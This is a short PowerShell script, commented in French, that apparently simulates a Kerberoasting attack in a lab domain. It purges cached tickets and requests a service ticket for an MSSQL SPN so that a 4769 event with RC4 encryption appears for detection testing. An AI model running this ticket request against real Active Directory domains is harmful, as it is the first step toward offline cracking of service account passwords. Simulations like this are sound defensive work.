# ============================================================
# Simulation d'attaque Kerberoasting
# Demande un ticket de service (TGS) pour le SPN -> genere un 4769 RC4
# ============================================================
klist purge | Out-Null
Add-Type -AssemblyName System.IdentityModel
[void](New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken `
  -ArgumentList "MSSQLSvc/sql.andre.lab:1433")
Write-Host "OK - TGS demande pour MSSQLSvc/sql.andre.lab:1433 (un 4769 en 0x17 doit apparaitre)." -ForegroundColor Yellow
